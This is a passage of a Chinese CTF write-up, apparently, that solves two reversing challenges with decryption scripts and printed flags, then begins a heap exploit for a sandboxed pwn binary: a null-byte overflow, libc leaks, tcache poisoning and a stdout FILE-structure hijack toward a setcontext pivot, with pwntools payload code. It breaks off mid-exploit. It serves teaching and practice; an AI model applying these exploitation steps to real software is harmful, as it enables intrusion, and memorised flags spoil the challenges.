004010e6:	83 7d c8 20          	cmp    DWORD PTR [ebp-0x38],0x20
004010ea:	7d 34                	jge    0x401120
004010ec:	8b 4d c8             	mov    ecx,DWORD PTR [ebp-0x38]
004010ef:	0f be 54 0d cc       	movsx  edx,BYTE PTR [ebp+ecx*1-0x34]
004010f4:	8b 45 f8             	mov    eax,DWORD PTR [ebp-0x8]
004010f7:	0f be 4c 05 cc       	movsx  ecx,BYTE PTR [ebp+eax*1-0x34]
004010fc:	03 ca                	add    ecx,edx
004010fe:	8b 55 f8             	mov    edx,DWORD PTR [ebp-0x8]
00401101:	88 4c 15 cc          	mov    BYTE PTR [ebp+edx*1-0x34],cl
00401105:	8b 45 f8             	mov    eax,DWORD PTR [ebp-0x8]
00401108:	0f be 4c 05 cc       	movsx  ecx,BYTE PTR [ebp+eax*1-0x34]
0040110d:	8b 55 c8             	mov    edx,DWORD PTR [ebp-0x38]
00401110:	0f be 44 15 cc       	movsx  eax,BYTE PTR [ebp+edx*1-0x34]
00401115:	33 c1                	xor    eax,ecx
00401117:	8b 4d c8             	mov    ecx,DWORD PTR [ebp-0x38]
0040111a:	88 44 0d cc          	mov    BYTE PTR [ebp+ecx*1-0x34],al
```

`add ecx,edx`​ 写回 ​`buf[j]`​，然后重新读这个新值，和 ​`buf[i]`​ 异或后写回 ​`buf[i]`。每一步都是 8 位截断。

第二圈按 ​`i`​ 逐字节异或 ​`0x403018` 开始的密钥。

```shell
$ objdump -D -b binary -m i386 -M intel --adjust-vma=0x401000 --start-address=0x40113c --stop-address=0x40115d mem_401000.bin
0040113c:	83 7d f8 20          	cmp    DWORD PTR [ebp-0x8],0x20
00401140:	7d 1d                	jge    0x40115f
00401142:	8b 45 f8             	mov    eax,DWORD PTR [ebp-0x8]
00401145:	0f be 88 18 30 40 00 	movsx  ecx,BYTE PTR [eax+0x403018]
0040114c:	8b 55 f8             	mov    edx,DWORD PTR [ebp-0x8]
0040114f:	0f be 44 15 cc       	movsx  eax,BYTE PTR [ebp+edx*1-0x34]
00401154:	33 c1                	xor    eax,ecx
00401156:	8b 4d f8             	mov    ecx,DWORD PTR [ebp-0x8]
00401159:	88 44 0d cc          	mov    BYTE PTR [ebp+ecx*1-0x34],al
```

密钥在运行时内存的 ​`0x403018`，取出来是 32 个可见字符。

```shell
$ python3 - <<'EOF'
d = open('mem_401000.bin', 'rb').read()
print(d[0x2018:0x2038])
EOF
b'gvab9f2lckzyqx9d6d2q5ujip8ddkbdr'
```

最后是 8 个 dword 比较，​`0x40115f`​ 到 ​`0x4011bc`​，全部相等才走到 ​`0x402138`​ 的 ​`Congratulations,you found it!!!`。

```shell
$ objdump -D -b binary -m i386 -M intel --adjust-vma=0x401000 --start-address=0x40115f --stop-address=0x4011c9 mem_401000.bin
0040115f:	8b 55 fc             	mov    edx,DWORD PTR [ebp-0x4]
00401162:	81 3a a4 d4 fa c1    	cmp    DWORD PTR [edx],0xc1fad4a4
00401168:	75 66                	jne    0x4011d0
0040116a:	8b 45 fc             	mov    eax,DWORD PTR [ebp-0x4]
0040116d:	81 78 04 a8 96 f4 c9 	cmp    DWORD PTR [eax+0x4],0xc9f496a8
00401174:	75 5a                	jne    0x4011d0
00401176:	8b 4d fc             	mov    ecx,DWORD PTR [ebp-0x4]
00401179:	81 79 08 f6 9a e9 d8 	cmp    DWORD PTR [ecx+0x8],0xd8e99af6
00401180:	75 4e                	jne    0x4011d0
00401182:	8b 55 fc             	mov    edx,DWORD PTR [ebp-0x4]
00401185:	81 7a 0c e4 8c ac c5 	cmp    DWORD PTR [edx+0xc],0xc5ac8ce4
0040118c:	75 42                	jne    0x4011d0
0040118e:	8b 45 fc             	mov    eax,DWORD PTR [ebp-0x4]
00401191:	81 78 10 af 9f a5 87 	cmp    DWORD PTR [eax+0x10],0x87a59faf
00401198:	75 36                	jne    0x4011d0
0040119a:	8b 4d fc             	mov    ecx,DWORD PTR [ebp-0x4]
0040119d:	81 79 14 56 26 f1 c7 	cmp    DWORD PTR [ecx+0x14],0xc7f12656
004011a4:	75 2a                	jne    0x4011d0
004011a6:	8b 55 fc             	mov    edx,DWORD PTR [ebp-0x4]
004011a9:	81 7a 18 bb 95 0a 32 	cmp    DWORD PTR [edx+0x18],0x320a95bb
004011b0:	75 1e                	jne    0x4011d0
004011b2:	8b 45 fc             	mov    eax,DWORD PTR [ebp-0x4]
004011b5:	81 78 1c 0d 37 0d 2e 	cmp    DWORD PTR [eax+0x1c],0x2e0d370d
004011bc:	75 12                	jne    0x4011d0
004011be:	68 38 21 40 00       	push   0x402138
004011c3:	ff 15 a4 20 40 00    	call   DWORD PTR ds:0x4020a4
```

逆回去分两步。先把目标按小端拆成 32 字节，逐字节异或密钥，得到变换后的 ​`buf`​；再反向处理每一对 ​`(j, j+1)`​。设正向是 ​`a' = a + b`​、​`b' = b ^ a'`​，那么 ​`b = b' ^ a'`​、​`a = a' - b`，加减都按 256 取模。

```shell
$ python3 - <<'EOF'
import struct

d = open('mem_401000.bin', 'rb').read()
key = d[0x403018 - 0x401000:0x403018 - 0x401000 + 32]
target = [0xc1fad4a4, 0xc9f496a8, 0xd8e99af6, 0xc5ac8ce4,
          0x87a59faf, 0xc7f12656, 0x320a95bb, 0x2e0d370d]
t = b''.join(struct.pack('<I', x) for x in target)
b = bytearray(t[i] ^ key[i] for i in range(32))
for j in range(0, 32, 2):
    i = j + 1
    bi = b[i] ^ b[j]
    b[j] = (b[j] - bi) & 0xff
    b[i] = bi
print(bytes(b).decode())
EOF
bac80acc1da24aa47b6a30f5ef683345
```

拿回原程序验证。

```shell
$ printf 'bac80acc1da24aa47b6a30f5ef683345\n' | wine rev2.exe
input your flag:Congratulations,you found it!!!
```

程序只认这 32 字节本体，按平台格式套上 ​`flag{}` 就是最终结果。

flag{bac80acc1da24aa47b6a30f5ef683345}

BASE

`rev1.zip`​ 里只有一个 ​`rev1.exe`​，解压后先确认样本类型和大小。​`find`​ 给出 ​`7680 bytes`​，​`file`​ 给出 ​`PE32 executable (console) Intel 80386, for MS Windows, 5 sections`，这是一个很小的 32 位 Windows 控制台程序，先按静态样本处理。

```shell
$ unzip -o rev1.zip
Archive:  rev1.zip
  inflating: rev1.exe
$ find . -maxdepth 2 -type f -printf '%p %s bytes\n'
./rev1.zip 3637 bytes
./rev1.exe 7680 bytes
$ file rev1.exe
rev1.exe: PE32 executable (console) Intel 80386, for MS Windows, 5 sections
```

`strings -a -n 3 rev1.exe`​ 里能看到程序自己的提示、​`%63s` 和 PDB 路径，说明输入走标准输入，校验结果只有对错两个分支。

```shell
$ strings -a -n 3 rev1.exe
...
Please input your flag:
%63s
Your flag is wrong!
Your flag is right!
...
D:\srouc\c\2026jxsez\Release\2026jxsez.pdb
...
```

`objdump -x`​ 的导入表里业务相关的只有 ​`printf`​ 和 ​`scanf`​，没有现成的加密库或网络函数，校验逻辑只能在这个 PE 里。接下来用 ​`objdump -d -Mintel` 找主函数。

```shell
$ objdump -x rev1.exe | sed -n '/The Import Tables/,/The Function Table/p'
...
DLL Name: MSVCR100.dll
...
0000209c  <none>  05e7  scanf
000020a4  <none>  05d7  printf
...
DLL Name: KERNEL32.dll
...
```

`objdump -d -Mintel rev1.exe`​ 的 ​`.text`​ 里，​`0x401150`​ 先引用 ​`0x402114`​ 的 ​`Please input your flag:`​，后面紧跟 ​`scanf`​ 的 ​`%63s`​ 参数，因此它是主函数。按这段指令整理成 C，输入缓冲区是 ​`[ebp-0x44]`​ 起的 ​`0x40`​ 字节，​`scanf`​ 宽度为 63，长度必须正好 16 字节，校验时按 8 字节分块调用 ​`0x401000`。

```c
void tea_like(uint32_t *v);

int check(void) {
    char buf[0x40];
    memset(buf + 1, 0, 0x3f);
    buf[0] = 0;
    printf("Please input your flag:");
    if (!scanf("%63s", buf)) return 0;
    int n = 0;
    while (buf[n]) n++;
    if (n != 0x10 || (n & 7)) {
        printf("Your flag is wrong!\n");
        return 0;
    }
    for (int i = 0; i < 0x10; i += 8) {
        uint32_t *v = (uint32_t *)(buf + i);
        tea_like(v);
        if (v[0] != *(uint32_t *)(0x4020f4 + i) ||
            v[1] != *(uint32_t *)(0x4020f8 + i)) {
            printf("Your flag is wrong!\n");
            return 0;
        }
    }
    printf("Your flag is right!\n");
    return 1;
}
```

主函数里真正决定分支的指令如下，​`0x4011af`​ 的 ​`cmp eax,0x10`​ 就是长度门槛，​`0x4011dd`​ 和 ​`0x4011e8` 是每个块两个 dword 的比较。

```shell
$ objdump -d -Mintel rev1.exe | sed -n '/401150/,/4011f6/p'
00401150: 55                    push   ebp
00401151: 8b ec                 mov    ebp,esp
00401153: 83 ec 4c              sub    esp,0x4c
...
00401161: 6a 3f                 push   0x3f
00401163: 8d 45 bd              lea    eax,[ebp-0x43]
00401166: 6a 00                 push   0x0
00401168: 50                    push   eax
00401169: c6 45 bc 00           mov    BYTE PTR [ebp-0x44],0x0
0040116d: e8 b2 08 00 00        call   0x401a24
00401178: 68 14 21 40 00        push   0x402114
0040117d: ff d7                 call   edi
0040117f: 8d 4d bc              lea    ecx,[ebp-0x44]
00401182: 51                    push   ecx
00401183: 68 2c 21 40 00        push   0x40212c
00401188: ff 15 9c 20 40 00     call   DWORD PTR ds:0x40209c
...
004011a0: 8a 08                 mov    cl,BYTE PTR [eax]
004011a2: 40                    inc    eax
004011a3: 84 c9                 test   cl,cl
004011a5: 75 f9                 jne    0x4011a0
004011a7: 2b c2                 sub    eax,edx
004011a9: 74 70                 je     0x40121b
004011ab: a8 07                 test   al,0x7
004011ad: 75 6c                 jne    0x40121b
004011af: 83 f8 10              cmp    eax,0x10
004011b2: 75 67                 jne    0x40121b
004011b4: 56                    push   esi
004011b5: 33 f6                 xor    esi,esi
004011b7: eb 07                 jmp    0x4011c0
...
004011c0: 8b 54 35 bc           mov    edx,DWORD PTR [ebp+esi*1-0x44]
004011c4: 8b 44 35 c0           mov    eax,DWORD PTR [ebp+esi*1-0x40]
004011c8: 8d 4d b4              lea    ecx,[ebp-0x4c]
004011cb: 51                    push   ecx
004011cc: 89 55 b4              mov    DWORD PTR [ebp-0x4c],edx
004011cf: 89 45 b8              mov    DWORD PTR [ebp-0x48],eax
004011d2: e8 29 fe ff ff        call   0x401000
004011d7: 8b 55 b4              mov    edx,DWORD PTR [ebp-0x4c]
004011dd: 3b 96 f4 20 40 00     cmp    edx,DWORD PTR [esi+0x4020f4]
004011e3: 75 2f                 jne    0x401214
004011e5: 8b 45 b8              mov    eax,DWORD PTR [ebp-0x48]
004011e8: 3b 86 f8 20 40 00     cmp    eax,DWORD PTR [esi+0x4020f8]
```

这里没有栈溢出点：​`scanf`​ 的宽度是 ​`%63s`​，​`buf`​ 从 ​`[ebp-0x44]`​ 到 canary 前有 ​`0x40`​ 字节，写入范围不会碰到 ​`[ebp-0x4]` 的 canary。真正的门槛是 16 字节长度和后面的变换。

`0x401000`​ 的 ​`ecx`​ 是 8 字节块指针，​`mov eax,[ecx]`​ 取第一个 dword，​`mov ecx,[ecx+4]`​ 后 ​`ecx`​ 变成第二个 dword，​`edx`​ 从 0 开始充当 ​`sum`​，​`esi=8`​ 控制外层循环。函数末尾重新从 ​`[ebp+8]`​ 取出块指针放到 ​`edx`​，再把 ​`eax`​、​`ecx`​ 写回 ​`[edx]`​、​`[edx+4]`，没有返回值，属于原地变换。把这段指令整理成 C，轮函数是：

```c
void tea_like(uint32_t *v) {
    uint32_t sum = 0;
    for (int i = 0; i < 32; i++) {
        sum += 0x9e3779b9;
        v[0] += ((v[1] << 4) + 0x01234567) ^ (v[1] + sum) ^ ((v[1] >> 5) + 0x89abcdef);
        v[1] += ((v[0] << 4) + 0xfedcba98) ^ (v[0] + sum) ^ ((v[0] >> 5) + 0x76543210);
    }
}
```

```shell
$ r2 -2 -q -c 'e scr.color=false; aaa; s 0x401000; pdf' rev1.exe
...
0x00401013      8bd9           mov ebx, ecx
0x00401015      c1e304         shl ebx, 4
0x00401018      81c367452301   add ebx, 0x1234567
0x0040101e      8dbc0ab979..   lea edi, [edx + ecx - 0x61c88647]
0x00401025      33fb           xor edi, ebx
0x00401027      8bd9           mov ebx, ecx
0x00401029      c1eb05         shr ebx, 5
0x0040102c      81eb11325476   sub ebx, 0x76543211
0x00401032      33fb           xor edi, ebx
0x00401034      03c7           add eax, edi
0x00401036      8bd8           mov ebx, eax
0x00401038      c1e304         shl ebx, 4
0x0040103b      81eb68452301   sub ebx, 0x1234568
0x00401041      8dbc02b979..   lea edi, [edx + eax - 0x61c88647]
0x00401048      33fb           xor edi, ebx
0x0040104a      8bd8           mov ebx, eax
0x0040104c      c1eb05         shr ebx, 5
0x0040104f      81c310325476   add ebx, 0x76543210
0x00401055      33fb           xor edi, ebx
0x00401057      03cf           add ecx, edi
...
0x00401132      0f85dbfeffff   jne 0x401013
```

`0x401000`​ 的外层循环是 8 次，但每次里连续做了四组更新。​`edx`​ 从 0 开始，第一组的 ​`sum`​ 项是 ​`edx + v - 0x61c88647`​，等价于 ​`v + sum + 0x9e3779b9`​；后续三组换成 ​`+0x3c6ef372`​、​`-0x255992d5`​、​`+0x78dde6e4`​，循环末尾再 ​`add edx,0x78dde6e4`，所以 8 次外层展开就是 32 轮。

把 ​`-0x61c88647`​ 写成无符号就是 ​`0x9e3779b9`​，​`-0x76543211`​ 是 ​`0x89abcdef`​，​`-0x1234568`​ 是 ​`0xfedcba98`​。四个常数正好是 ​`0x01234567`​、​`0x89abcdef`​、​`0xfedcba98`​、​`0x76543210`，轮函数就是换了密钥的 TEA。

`.rdata`​ 里 ​`0x4020f4`​ 开始的 16 字节是密文，​`0x402104` 开始紧跟着四个密钥常量。

```shell
$ objdump -s -j .rdata rev1.exe | sed -n '/4020f0/,/402110/p'
4020f0 90304000 efe4da8b 5eb608ac 8553de23  .0@.....^....S.#
402100 5e67771a 67452301 efcdab89 98badcfe  ^gw.gE#.........
402110 10325476 506c6561 73652069 6e707574  .2TvPlease input
```

按小端读，两块密文分别是 ​`ef e4 da 8b 5e b6 08 ac`​ 和 ​`85 53 de 23 5e 67 77 1a`​；密钥是 ​`0x01234567`​、​`0x89abcdef`​、​`0xfedcba98`​、​`0x76543210`​。逆向轮函数后，解密只需从 ​`sum = 32 * delta`​ 开始，每轮先减 ​`v1`​ 再减 ​`v0`​，最后 ​`sum -= delta`。

```python
import struct

ct = bytes.fromhex("efe4da8b5eb608ac8553de235e67771a")
k = [0x01234567, 0x89ABCDEF, 0xFEDCBA98, 0x76543210]
delta = 0x9E3779B9
mask = 0xFFFFFFFF

def u32(x):
    return x & mask

def decrypt(block):
    v0, v1 = struct.unpack("<II", block)
    total = u32(delta * 32)
    for _ in range(32):
        v1 = u32(v1 - (u32((v0 << 4) + k[2]) ^ u32(v0 + total) ^ u32((v0 >> 5) + k[3])))
        v0 = u32(v0 - (u32((v1 << 4) + k[0]) ^ u32(v1 + total) ^ u32((v1 >> 5) + k[1])))
        total = u32(total - delta)
    return struct.pack("<II", v0, v1)

print((decrypt(ct[:8]) + decrypt(ct[8:])).decode())
```

脚本执行后得到 ​`oac6dabo3cdac95b`​。把这个串喂回原程序，确认不是只对上了静态数据，命令在 wine 下执行，退出码为 0，回显 ​`Your flag is right!`。

```shell
$ printf 'oac6dabo3cdac95b\n' | WINEDEBUG=-all timeout 10 wine ./rev1.exe 2>/dev/null
Please input your flag:Your flag is right!
```

程序只接受这 16 字节，明文就是最后的 flag。

oac6dabo3cdac95b

## Pwn

### anneal

选手附件.zip 解开只有三个文件，​`ld-linux-x86-64.so.2`​ 236616 字节、​`libc.so.6`​ 2129424 字节、​`pwn` 14400 字节，前两个是题目自带的 loader 和 libc，必须用它们跑。

```shell
$ unzip -o 选手附件.zip
Archive:  ../选手附件.zip
  inflating: ld-linux-x86-64.so.2
  inflating: libc.so.6
  inflating: pwn
$ file pwn libc.so.6
pwn:                  ELF 64-bit LSB pie executable, x86-64, ... stripped
libc.so.6:            ELF 64-bit LSB shared object, x86-64, ... stripped
$ checksec --file=pwn
[*] '/tmp/anneal/x/pwn'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
```

保护全开而且符号被剥掉，只能从反汇编入手。直接跑，它先吐一个单词，然后等输入，EOF 就退出。

```shell
$ ./ld-linux-x86-64.so.2 --library-path . ./pwn
anneal
```

`strings`​ 里除了 ​`anneal`​ 和十六进制字符表 ​`0123456789abcdef`​，导入的函数是 ​`read/write/malloc/free/malloc_usable_size/_exit/exit/alarm/prctl`​，​`prctl` 这个导入基本就是在装沙箱。

```shell
$ strings -a pwn | head -40
/lib64/ld-linux-x86-64.so.2
prctl
__stack_chk_fail
free
read
_exit
malloc
__libc_start_main
malloc_usable_size
write
alarm
libc.so.6
...
anneal
0123456789abcdef
```

`readelf -lW`​ 里 GNU_STACK 是 ​`RW`​ 没有 ​`E`​，栈不可执行；RW 段从 ​`0x3d70`​ 起、文件里只有 ​`0x2a0`​ 字节、内存里却是 ​`0x4370`​，说明 0x8000 之后全是 bss 里的运行区。​`.rodata`​ 的 ​`0x2020`​ 处正好 43 条 BPF，第一条读 arch 和 ​`0xc000003e`​ 比，不等就 ​`0x80000000` 杀进程。

```shell
$ readelf -lW pwn | grep -E 'LOAD|GNU_STACK'
  LOAD           0x002d70 0x0000000000003d70 ... 0x0002a0 0x004370 RW  0x1000
  GNU_STACK      0x000000 0x0000000000000000 ... 0x000000 0x000000 RW  0x10
$ objdump -s -j .rodata pwn | head -6
 2020 20000000 04000000 15000100 3e0000c0  ...........>...
 2030 06000000 00000080 20000000 00000000  ........ .......
 2040 15000001 00000000 06000000 0000ff7f  ................
```

按 ​`0x15 ... 0x06 0x7fff0000`​ 的成对模式把白名单拆出来，放行的是 ​`read(0) write(1) close(3) fstat(5) lseek(8) mmap(9) munmap(11) brk(12) rt_sigaction(13) rt_sigprocmask(14) rt_sigreturn(15) ioctl(16) exit(60) futex(202) exit_group(231) openat(257) newfstatat(262) getrandom(318) rseq(334)`，其余全走 KILL_PROCESS。execve 被堵死，最后只能靠 openat/read/write 把文件读出来。

反汇编入口在 ​`0x1570`​，真正的 main 在 ​`0x10e0`​：先 ​`alarm(0x37)`​（55 秒），再调 ​`0x1680`​ 装过滤器，然后 ​`write(1,"anneal\n",7)`​，最后从 ​`rsp+0xc` 读 4 字节长度。

```asm
    10e2:	bf 37 00 00 00       	mov    edi,0x37
    110d:	e8 5e ff ff ff       	call   1070 <alarm@plt>
    1112:	e8 69 05 00 00       	call   1680
    1146:	be 04 00 00 00       	mov    esi,0x4
    114b:	48 8d 7c 24 0c       	lea    rdi,[rsp+0xc]
    1150:	e8 cb 05 00 00       	call   1720
```

读完先把 ​`len-6`​ 和 ​`0x3ffa`​ 比较，​`ja`​ 就退出，长度只能落在 6 到 0x4000；随后把整段读进 bss 的 ​`0x4060`，读出 0 字节也直接退。

```asm
    1155:	8b 74 24 0c          	mov    esi,DWORD PTR [rsp+0xc]
    1159:	8d 46 fa             	lea    eax,[rsi-0x6]
    115c:	89 35 ea 2e 00 00    	mov    DWORD PTR [rip+0x2eea],esi        # 404c
    1162:	3d fa 3f 00 00       	cmp    eax,0x3ffa
    1167:	0f 87 bb 01 00 00    	ja     1328
```

数据不直接执行，先按字节异或：状态从 ​`0xc3a5e197`​ 起步，第 i 字节异或 ​`state >> ((i&3)*8)`​ 的低 8 位，然后 ​`state = state*0x1000193 + i - 0x7ee3623b`。

```asm
    118e:	ba 97 e1 a5 c3       	mov    edx,0xc3a5e197
    1198:	89 c1                	mov    ecx,eax
    119a:	41 89 d1             	mov    r9d,edx
    119d:	69 d2 93 01 00 01    	imul   edx,edx,0x1000193
    11a3:	83 e1 03             	and    ecx,0x3
    11a6:	c1 e1 03             	shl    ecx,0x3
    11a9:	41 d3 e9             	shr    r9d,cl
    11ac:	44 30 0c 03          	xor    BYTE PTR [rbx+rax*1],r9b
    11b0:	8d 94 02 c5 9d 1c 81 	lea    edx,[rdx+rax*1-0x7ee3623b]
```

解密完先比前 4 字节是不是 ​`ANNL`​（​`0x4c4e4e41`​），再把第 4、5 字节当 16 位校验和：对偏移 6 之后的 body 做 ​`eax=0x6d3a9c1; eax=(eax^b)*0x1000193`​，最后取 ​`ax` 相比。

```asm
    11c9:	81 3d 8d 2e 00 00 41 	cmp    DWORD PTR [rip+0x2e8d],0x4c4e4e41
    11d0:	4e 4e 4c
    11d3:	0f 85 4f 01 00 00    	jne    1328
    11fb:	b8 c1 a9 d3 06       	mov    eax,0x6d3a9c1
    1200:	0f b6 0a             	movzx  ecx,BYTE PTR [rdx]
    1203:	48 83 c2 01          	add    rdx,0x1
    1207:	31 c8                	xor    eax,ecx
    1209:	69 c0 93 01 00 01    	imul   eax,eax,0x1000193
    1214:	0f b7 c0             	movzx  eax,ax
    1217:	44 39 c0             	cmp    eax,r8d
    121a:	0f 85 08 01 00 00    	jne    1328
```

头部对上就进分发循环，执行计数在 ​`0x4044`​，超过 ​`0x384`​（900 条）就退出。分发按首字节走：​`0xa3`​ 分配、​`0x17`​ 读入、​`0x5c`​ 释放、​`0x91`​ 泄露、​`0x2e`​ 校验、​`0xde`​ 退出。分配读 ​`slot=buf[i+1]`​、​`size=u16(buf[i+2..3])`​，要求 ​`slot<=7`​、​`size-0x18<=0x7e8`​，也就是 0x18 到 0x800；槽表在 ​`0x8060`，每项 16 字节（指针 8、size 4、used 4）。

```asm
    123e:	3d 84 03 00 00       	cmp    eax,0x384
    1243:	0f 87 df 00 00 00    	ja     1328
    1455:	41 8d 44 24 e8       	lea    eax,[r12-0x18]
    145a:	3d e8 07 00 00       	cmp    eax,0x7e8
    145f:	0f 87 c3 fe ff ff    	ja     1328
    1465:	41 0f b7 fc          	movzx  edi,r12w
    1469:	e8 42 fc ff ff       	call   10b0 <malloc@plt>
```

读入是 ​`read(slot->ptr, slot->size)`​，读不满就一直读；释放会 ​`free`​ 并把槽清零；泄露最多 4 次，​`offset`​ 必须 8 对齐、​`offset+8<=size`，输出 16 个十六进制字符加换行。

`0x2e`​ 这条最特别：先看 ​`size & 0xf == 8`​，再要求 ​`malloc_usable_size(ptr) == size`​，再查前 4 字节是不是 ​`QENQ`​，全过之后在 ​`ptr[size]` 写一个 0。

```asm
    12b7:	89 e8                	mov    eax,ebp
    12b9:	83 e0 0f             	and    eax,0xf
    12bc:	83 f8 08             	cmp    eax,0x8
    12bf:	0f 85 c7 01 00 00    	jne    148c
    12c5:	4c 8b 21             	mov    r12,QWORD PTR [rcx]
    12c8:	4c 89 e7             	mov    rdi,r12
    12cb:	e8 b0 fd ff ff       	call   1080 <malloc_usable_size@plt>
    12d6:	48 39 e8             	cmp    rax,rbp
    12d9:	0f 85 ad 01 00 00    	jne    148c
    12df:	41 80 3c 24 51       	cmp    BYTE PTR [r12],0x51
    ...
    130e:	41 c6 04 2c 00       	mov    BYTE PTR [r12+rbp*1],0x0
```

请求大小满足 ​`size % 16 == 8`​ 时 ​`malloc_usable_size`​ 正好等于请求值，​`ptr[size]` 就落在下一个 chunk 的 size 字段上；清掉最低字节，0x1f1 变成 0x100，同时把 PREV_INUSE 也清了。整个 VM 只有这一处越界写，剩下的利用都从这一个 null 字节长出来。

写个汇编器把指令拼成明文，再套前面那层异或和校验。先只用 alloc/fill/leak 验证协议。

```python
import struct
from pwn import *

def checksum(body):
    e = 0x6d3a9c1
    for b in body:
        e = ((e ^ b) * 0x1000193) & 0xffffffff
    return e & 0xffff

def encrypt(plain):
    out = bytearray(plain)
    st = 0xc3a5e197
    for i in range(len(out)):
        out[i] ^= (st >> ((i & 3) * 8)) & 0xff
        st = (st * 0x1000193 + i - 0x7ee3623b) & 0xffffffff
    return bytes(out)

class Asm:
    def __init__(self):
        self.code = bytearray()
        self.feeds = []
    def alloc(self, s, sz):
        self.code += bytes([0xa3, s]) + struct.pack("<H", sz)
    def fill(self, s, data=b""):
        self.code += bytes([0x17, s])
        self.feeds.append(data)
    def free(self, s):
        self.code += bytes([0x5c, s])
    def check(self, s):
        self.code += bytes([0x2e, s])
    def leak(self, s, off):
        self.code += bytes([0x91, s]) + struct.pack("<H", off)
    def leave(self):
        self.code += bytes([0xde])
    def payload(self):
        body = bytes(self.code)
        return encrypt(b"ANNL" + struct.pack("<H", checksum(body)) + body)

a = Asm()
a.alloc(0, 0x100)
a.fill(0, b"A" * 0x100)
a.leak(0, 0)
a.leak(0, 0x10)
a.leave()
p = process(["./ld-linux-x86-64.so.2", "--library-path", ".", "./pwn"])
p.recvuntil(b"anneal\n")
pl = a.payload()
p.send(struct.pack("<I", len(pl)) + pl)
for blob in a.feeds:
    p.send(blob)
print(p.recvn(34, timeout=5))
```

按协议发一条 ​`alloc(0,0x100)`​、​`fill`​、两次 ​`leak`​、​`exit`​，回来两个 ​`4141414141414141`，说明长度、异或、校验和槽位全对上了。

```shell
$ python3 proto.py
b'4141414141414141\n4141414141414141\n'
```

接下来先拿 libc 和堆地址。申请 ​`L0(0x4f8)`​、​`g1(0x1f8)`​、​`L1(0x4f8)`​、​`g2(0x1f8)`​，中间夹的 0x200 块是防止释放后合并的挡板；​`free(L0); free(L1)`​ 之后两个 0x500 块进 unsorted，再 ​`malloc(0x4f8)` 会把最老的 L0 取回来，它的 fd 是 unsorted 头，bk 指向 L1。

```shell
$ python3 t4.py
libc_leak=0x7fa64b7d9b20 heap_leak=0x555556c28090
'[heap]' [('0x555556c27000', '0x555556c48000', 'rw-p')]
'/tmp/anneal/x/libc.so.6' [('0x7fa64b5d5000', ...), ...]
libc_leak - libc_base = 0x204b20
```

`0x204b20`​ 就是 ​`main_arena.bins[0]`​，拿 ​`leak-0x204b20`​ 当地址去读，第一页是 ​`\x7fELF`​，stdout 结构的 ​`_flags`​ 是 ​`0xfbad2084`​，基址算对了。堆那次泄露给的是 L1 的 chunk 地址，后面所有布局都以它做基准：​`A = L1+0x700`​ 是 A 的 chunk 地址，​`L0 = L1-0x700`​，L0 的用户指针 ​`W = L1-0x6f0`。

然后是合并。先申请 7 个 0x100 的填充块再全部释放，把 tcache[0x100] 塞满，这样等 B 的 size 被改成 0x100 之后 free 它才不会直接进 tcache。再按顺序申请 ​`A(0x1e8)`​、​`B(0x1e8)`​、​`guard(0x1f8)`​，chunk 分别是 0x1f0、0x1f0、0x200。A 的数据区末尾 8 字节正好盖住 B 的 prev_size，所以 A 的 fill 要把它写成 0x100，同时在 A 内部伪造 chunk ​`F = A+0xf0 = B-0x100`。

具体偏移按 ​`A_user = A+0x10`​ 算：F 的头在 0xe0，size 在 0xe8 写 0x100，fd 在 0xf0 写 ​`S-0x18`​，bk 在 0xf8 写 ​`S-0x10`​，​`S = A+0x1a0`​ 处写 F 本身，偏移 0x1e0 写 B 的 prev_size。B 的数据在偏移 0xf8 放一个假的下一个 chunk 头，size 写 0x101。guard 的数据偏移 8 写 1，给后面 ​`inuse_bit_at_offset` 用。

`check(A)`​ 把 B 的 size 清成 0x100，​`free(B)`​ 触发向后合并：​`prev_size`​ 是 0x100、​`chunksize(F)`​ 也是 0x100，​`unlink_chunk`​ 里 ​`chunksize(F) == chunksize(F+0x100)` 成立，fd/bk 的自引用检查也过，最后合并出 0x200 的块塞进 unsorted。

第一次跑挂在 ​`double free or corruption (!prev)`​。真实二进制里看不到这句话，因为 malloc_printerr 用 writev 输出，而 writev 不在白名单里，进程直接吃 SIGSYS；把装沙箱那条 ​`call 1680`​ 补成 5 个 nop 之后才看到原文。原因是假的下一个 chunk size 写成了 0x100，​`prev_inuse(nextchunk)`​ 读到 0，改成 0x101 就过了。合并后拿 ​`/proc/pid/mem` 直接看内存确认：B 的 size 变成 0x100，F 的头是 0x200，unsorted 的 fd/bk 也写回去了。

合并出来的 F 还在 unsorted，​`malloc(0x1f8)`​ 正好整块取回。要让 tcache 投毒生效，那条 bin 里得有两条：先释放 guard（0x200 进 tcache），再释放 F，计数才变 2。第一次只放了 F 一条，第二次 malloc 就走了普通路径，返回一个普通堆块，​`tcache->entries[0x1e]` 还停在写进去的 stdout 上。

投毒值按 safe-linking 算，​`F_user = F+0x10`​，写 ​`stdout ^ ((F+0x10)>>12)`​，位置在 A 数据偏移 0xf0，因为 A 的数据正好盖住 F 的用户区开头。两次 ​`malloc(0x1f8)`​：第一次拿回 F，第二次直接返回 ​`_IO_2_1_stdout_`（libc+0x2055c0，16 字节对齐），槽 2 的指针就是它。

stdout 在 libc 数据段，可写。用 fill 覆盖 0x1f8 字节，字段按 ​`_IO_FILE_plus`​ 排：​`_flags=0x8000`​、​`_IO_write_base=0`​、​`_IO_write_ptr=1`​、​`_chain=0`​、​`_fileno=1`​、​`_lock=0x100`​、​`_wide_data=W`​、​`_freeres_list=pop rsp; ret`​、​`_mode=0`​、vtable=​`_IO_wfile_jumps`（libc+0x203228）。

触发走 exit(0)：​`_IO_cleanup`​ 进 ​`_IO_flush_all_lockp`​，​`_mode<=0`​ 且 ​`write_ptr>write_base`​ 成立就 ​`_IO_OVERFLOW`​，vtable 指向 ​`_IO_wfile_jumps`​，一路 ​`_IO_wfile_overflow`​、​`_IO_wdoallocbuf`​，里面是 ​`call *0x68(%rax)`​，rax 来自 ​`_wide_data->_wide_vtable`。

`__doallocate`​ 最初想填 ​`setcontext+61`​，但那条指令用的是 rdx：​`mov rsp,[rdx+0xa0]`​。​`_IO_wdoallocbuf`​ 调用点上 rdi 是 FILE*，rdx 不是它，只能放弃。改成 setcontext 入口 ​`0x4a960`​：入口先 ​`push rdi`​，做一次 ​`rt_sigprocmask(2, rdi+0x128, 0, 8)`​，​`pop rdx`​ 之后 rdx 就等于传进来的 rdi，后面的 ​`mov rsp,[rdx+0xa0]` 才成立。这个 syscall 在 seccomp 白名单里（14），不会被杀。

